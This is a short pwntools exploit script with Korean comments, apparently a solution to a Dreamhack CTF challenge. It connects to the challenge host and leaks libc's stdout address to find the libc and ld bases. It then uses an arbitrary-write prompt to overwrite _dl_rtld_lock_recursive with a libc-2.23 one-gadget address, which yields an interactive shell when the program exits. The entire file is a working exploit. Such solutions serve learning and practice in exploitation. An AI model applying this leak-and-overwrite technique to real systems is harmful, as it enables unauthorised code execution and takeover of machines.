from pwn import *

# 서버 연결
p = remote("host8.dreamhack.games", 13016)
libc = ELF("./libc-2.23.so")

# Libc Leak: stdout 주소를 통해 libc_base 계산
p.recvuntil("stdout: ")
stdout = int(p.recvline()[:-1], 16)
libc_base = stdout - libc.symbols['_IO_2_1_stdout_']

# LD Base 계산: libc와 ld 사이의 고정 오프셋(0x3ca000) 활용
ld_base = libc_base + 0x3ca000

# 타겟 설정: _dl_rtld_lock_recursive (종료 시 호출되는 락 함수 포인터)
dl_rtld_lock_recursive = ld_base + 0x226f48 

# One Gadget 선정: libc-2.23 대표 가젯 중 환경에 최적화된 0x4527a 사용. idx 바꿔가며 테스트.
one_gadgets = [0x45226, 0x4527a, 0xf03a4, 0xf1247]
target_value = libc_base + one_gadgets[1] 

# Arbitrary Write 수행: 타겟 주소에 가젯 주소를 덮어씀
p.sendlineafter("addr: ", str(dl_rtld_lock_recursive).encode())
p.sendlineafter("value: ", str(target_value).encode())

p.interactive()